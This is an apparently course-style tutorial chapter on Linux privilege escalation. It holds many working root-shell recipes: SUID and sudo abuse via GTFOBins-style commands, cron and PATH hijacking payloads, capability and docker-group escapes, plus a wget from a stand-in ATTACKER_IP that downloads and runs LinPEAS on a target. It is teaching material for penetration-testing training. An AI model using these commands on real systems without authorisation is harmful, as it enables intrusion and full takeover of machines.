---
title: "Linux — Privilege Escalation"
theme: "Systems / Linux"
level: "Intermediate → Advanced"
language: en
related_rooms:
  - "Linux Fundamentals Part 2"
  - "Linux Shells"
tags: [linux, privesc, suid, sudo, gtfobins, cron, capabilities, path, escalation]
updated: 2026-09-20
---

# Linux — Privilege Escalation

> **In one sentence.** You almost always land on a machine as an ordinary user. Privilege
> escalation (*privesc*) is the art of becoming **root** by exploiting not the password —
> which you almost never crack — but the **misconfigurations** the administrator left
> behind.

**Guiding analogy.** You are an intruder already inside the building, but stuck in the
basement with an intern's badge. Escalation is not breaking down the director's door: it is
finding the door the caretaker left ajar, the key forgotten under a flowerpot, the freight
lift nobody thought to lock. Root is not smashed open — it is **picked** from negligence.

> **The founding principle.** A system's security is not that of its root password, but that
> of its **weakest link**. A single writable script, a single ill-chosen SUID binary, a
> single over-generous line in `sudoers` is enough. The operator's job is a **methodical
> enumeration** of every link.

---

## 1. The method: enumerate before exploiting

90% of escalation is **reconnaissance**. You do not guess the flaw, you find it by combing
the machine. The opening reflex, in order:

```bash
whoami                              # who am I?
id                                  # my UID/GID and above all my GROUPS
sudo -l                             # what can I run as root? (THE first test)
hostname; uname -a                  # which system, which kernel (versions = CVEs)
cat /etc/os-release                 # which distribution
ps aux                              # what is running, under which identity
netstat -tulpn 2>/dev/null || ss -tulpn  # which services listen
cat /etc/crontab                    # system scheduled tasks
env                                 # environment variables (secrets, PATH)
```

**Automation — LinPEAS.** By hand it is slow; dedicated tools review everything in
seconds. The standard is **LinPEAS**:

```bash
# On the attack machine, serve the script:
python3 -m http.server 8000
# On the target:
cd /tmp
wget http://ATTACKER_IP:8000/linpeas.sh
chmod +x linpeas.sh
./linpeas.sh | tee result.txt        # run AND keep a copy
```

> **Think like an operator.** LinPEAS highlights the most promising leads in **red/yellow**
> (`95% probable`): unusual SUIDs, exploitable sudo, lingering passwords, modifiable cron
> jobs. But **never trust the tool blindly**: it misses things, and above all it does not
> *understand* context. The human eye that read this chapter spots paths LinPEAS ignores.
> The tool speeds up enumeration; it does not replace reasoning.

> **Alternatives**: `LinEnum`, `linux-smart-enumeration` (lse.sh), `pspy` (spies on
> processes and cron **without being root** — invaluable for watching a root cron run).

---

## 2. SUID binaries — the great classic

Recall from chapter 01: a **SUID** binary runs with its **owner's** rights, not the
launcher's. If a root-owned program has the SUID bit **and** you can subvert its behaviour,
you execute code **as root**.

```bash
# Hunt every SUID binary owned by root:
find / -perm -4000 -type f 2>/dev/null
find / -perm -u=s -type f 2>/dev/null      # equivalent
```

A permission of `rws` (the `s` in place of the owner's `x`) marks SUID:

```
-rwsr-xr-x 1 root root 40128 ... /usr/bin/passwd
   ↑
   s = SUID: this binary runs as root
```

**The approach:** for each unusual SUID found, consult **GTFOBins** (gtfobins.github.io), a
database that catalogues, for hundreds of common binaries, **how to subvert them** to read a
protected file, write, or get a shell.

Some of the most frequent examples:

```bash
# If find is SUID:
./find . -exec /bin/sh -p \; -quit
# If cp is SUID: overwrite /etc/passwd or read /etc/shadow
# If nmap (old) is SUID:
nmap --interactive        # then  !sh
# If bash is SUID:
./bash -p                  # -p = preserve privileges → root shell
```

> **The `-p` that changes everything.** Many shells deliberately **drop** SUID privileges
> at startup (a security measure). The `-p` option (`bash -p`, `/bin/sh -p`) **forces
> keeping** the effective UID. It is a textbook case of **disobedience**: the system tries
> to strip the privilege from you, you tell it "no, keep it".

> **On defence.** Regularly audit the SUID list, remove the bit from binaries that do not
> need it (`chmod u-s`), and be wary of any SUID outside the system's standard set.

---

## 3. Misconfigured `sudo` — the royal door

`sudo -l` lists what the current user may run as root. **It is the very first test to
run.** Three main exploitation cases:

### 3.1 A specific command allowed via sudo

```
User ablo may run the following commands:
    (root) NOPASSWD: /usr/bin/vim
```

Here `ablo` can launch `vim` as root **without a password**. But vim can open a shell. Per
GTFOBins:

```bash
sudo vim -c ':!/bin/bash'      # → root shell
```

The list of programs exploitable this way is vast: `vim`, `less`, `more`, `man`, `awk`,
`find`, `python`, `perl`, `nmap`, `tar`, `zip`… Almost any reasonably powerful program can,
one way or another, launch a command. **GTFOBins gives the recipe for each.**

### 3.2 `sudo ALL` or an over-broad wildcard

```
    (ALL : ALL) ALL
```

The user can do anything as root: `sudo su` or `sudo -i` and it is over.

### 3.3 Advanced bypasses

```bash
# LD_PRELOAD (if env_keep contains LD_PRELOAD in sudoers):
# compile a malicious library and preload it
sudo LD_PRELOAD=/tmp/shell.so an_allowed_command

# sudo CVE (Baron Samedit, CVE-2021-3156): buffer overflow
# affecting sudo < 1.9.5p2 — root with no sudo permission at all.
sudo --version        # check the version first
```

> **Think like an operator.** `sudo -l` enumerates not just "rights" but the
> **administrator's misjudgements**. Allowing `sudo tar` "just for backups" actually opens
> a full root shell, because `tar` can run a command via `--checkpoint-action`. The admin
> thinks they are handing over one key; they hand over the whole ring. Always cross every
> `sudo -l` line with GTFOBins.

---

## 4. Exploitable cron jobs

A cron running **as root** that executes a script **you can modify** = guaranteed root
within the cron's interval.

```bash
cat /etc/crontab                          # system cron (shows the user)
ls -la /etc/cron.d/ /etc/cron.daily/
# Spot a writable script launched by root:
find / -writable -type f 2>/dev/null | grep -vE "^/proc|^/sys"
```

If `/etc/crontab` contains `* * * * * root /opt/backup.sh` and `/opt/backup.sh` is
writable:

```bash
echo 'cp /bin/bash /tmp/rootbash; chmod +s /tmp/rootbash' >> /opt/backup.sh
# Wait a minute, then:
/tmp/rootbash -p                          # root shell
```

> **Two cron traps to exploit.**
> 1. **Relative path in a root cron.** If the cron calls `backup.sh` (no absolute path) and
>    you control the `PATH`, you place your own `backup.sh` ahead in `PATH` (see §5).
> 2. **Wildcard in a cron `tar`/`chown`** (`tar -czf backup.tgz *`). You drop files named
>    like **options** (`--checkpoint-action=exec=sh`) into the folder, and `tar` interprets
>    them as arguments. This is *wildcard injection*.

> **pspy** lets you **watch** these cron jobs run in real time without being root — ideal
> for discovering a hidden cron that does not appear in `crontab -l`.

---

## 5. PATH hijacking

The `PATH` is the list of folders where the shell looks for commands. If a privileged
program calls a command **without an absolute path** (`service` instead of
`/usr/sbin/service`), you can make it execute **your** version.

```bash
# A SUID binary calls "service" without an absolute path?
cd /tmp
echo '/bin/bash -p' > service            # our fake "service"
chmod +x service
export PATH=/tmp:$PATH                    # put /tmp FIRST in PATH
/path/to/the/suid_binary                 # it runs OUR service → root
```

> **Disobey — the principle.** The program trusts the `PATH` to find its tools. But the
> `PATH` is a **variable you control**. You are told "this binary calls the system command
> `service`" — you answer "fine, but *my* definition of `service` comes before its own".
> Implicit trust is the flaw.

---

## 6. Linux capabilities

*Capabilities* split root's superpowers into fine-grained rights. Some, granted to a binary,
allow direct escalation.

```bash
getcap -r / 2>/dev/null                   # list binaries with capabilities
```

The most dangerous: `cap_setuid`. Example with Python:

```
/usr/bin/python3 = cap_setuid+ep
```

```bash
./python3 -c 'import os; os.setuid(0); os.system("/bin/bash")'   # → root
```

`cap_dac_read_search` lets you read any file (hence `/etc/shadow`). GTFOBins also covers
capabilities.

---

## 7. Membership of powerful groups

The user's groups (`id`) are sometimes a direct escalation:

| Group | Why it is root |
|---|---|
| `sudo` / `wheel` / `admin` | Can run commands as root (see §3) |
| `docker` | The Docker daemon runs as root: `docker run -v /:/mnt -it alpine chroot /mnt sh` mounts the whole host disk as root |
| `lxd` / `lxc` | Create a privileged container that mounts the host disk |
| `disk` | Raw disk access: read `/etc/shadow` via `debugfs`, or write directly |
| `adm` | Read all logs (info gathering, logged passwords) |

> **Think like an operator — the `docker` group.** It is the most elegant escalation there
> is. No flaw, no exploit: the `docker` group is **by design** equivalent to root, because
> it drives a daemon that is itself root. An admin who adds a colleague to the `docker`
> group "so they can run containers" has just handed them root unknowingly:
>
> ```bash
> docker run -v /:/mnt --rm -it alpine chroot /mnt sh
> ```

---

## 8. Other vectors to know

| Vector | Test | Exploitation |
|---|---|---|
| **Writable `/etc/passwd`** | `ls -l /etc/passwd` | Add a root line with a password of your choosing (`openssl passwd`) |
| **Readable `/etc/shadow`** | `ls -l /etc/shadow` | Extract the root hash and crack it (see [[15-crypto-password-cracking]]) |
| **NFS `no_root_squash`** | `cat /etc/exports` | Mount the share, drop a SUID from a machine where you are root |
| **Lingering passwords** | `grep -riE "password\|passwd" /var /etc /home 2>/dev/null` | Reuse on root or other accounts |
| **History and config** | `cat ~/.bash_history ~/.*_history`, `.git/config` | Typed or stored secrets |
| **Kernel exploit** | `uname -r` → find the CVE | Last resort (crash risk): DirtyPipe, DirtyCow… |

> **The kernel exploit, last.** A kernel exploit (DirtyCow, DirtyPipe) gives root
> spectacularly, but it can **crash the machine** — unacceptable in a serious engagement,
> where you must preserve the target. Use it only when everything else has failed, and never
> on a production system without explicit agreement.

---

## 9. Think like an operator — the order of battle

After access, escalation enumeration follows a priority (from most to least frequent):

```
1. sudo -l                    → misconfigured sudo? (GTFOBins)
2. id                         → docker/lxd/disk/adm group?
3. find / -perm -4000         → exploitable SUID? (GTFOBins)
4. getcap -r /                → dangerous capability?
5. cat /etc/crontab + pspy    → modifiable root cron?
6. grep -r password           → reusable credentials?
7. ls -l /etc/passwd /etc/shadow  → critical files writable/readable?
8. uname -a → kernel CVE      → last resort
```

Each line is a **hypothesis of negligence**. You test them all, methodically. One that
holds, and you go from intern to director.

---

## 10. Disobey

- **You are told "you are a limited user".** The limit is only a sum of configuration
  assumptions. Each is testable, and a single one badly set is enough to void it.
- **You are told "this shell drops privileges".** `bash -p` tells it to keep them. The
  security measure was optional; you choose the opposite option.
- **You are told "sudo is for administrators only".** Perhaps, but `sudo -l` reveals they
  left you *one* "harmless" command — and that command can open a shell. The exception
  becomes the rule.
- **You are told "this script is only editable by root".** Actually verify it (`ls -l`)
  instead of believing it. Half of escalations come from an over-generous `chmod` nobody
  reviewed.

> **Principle.** The administrator secures what they **see**: the root password, the
> firewall, the updates. The operator attacks what they **forgot**: the cron from two years
> ago, the SUID on a debug tool, the colleague added to the docker group. Privilege
> escalation is the revenge of the forgotten on the intended.

---

## Key takeaways

1. **Enumerate first**, exploit second. LinPEAS speeds it up, but reasoning decides.
2. **`sudo -l` first**: cross every line with **GTFOBins**.
3. **`find / -perm -4000`**: every non-standard SUID is a lead; `bash -p` keeps privileges.
4. **`id`**: the `docker`, `lxd`, `disk` groups are root in disguise.
5. **Root cron + writable script** = root within the cron interval.
6. **PATH hijacking**: a call without an absolute path trusts a variable you control.
7. **Kernel exploit last**: it can break everything.

---

## See also

- [[01-linux-command-line]] — permissions, SUID, `find`, `sudo -l`
- [[02-linux-users-processes]] — cron, services, groups, `/etc/passwd`
- [[15-crypto-password-cracking]] — cracking a root hash pulled from `/etc/shadow`
- [[10-shells-and-reverse-shells]] — stabilise the shell before escalating
- **External resource**: GTFOBins (gtfobins.github.io) — the bible of binary subversion
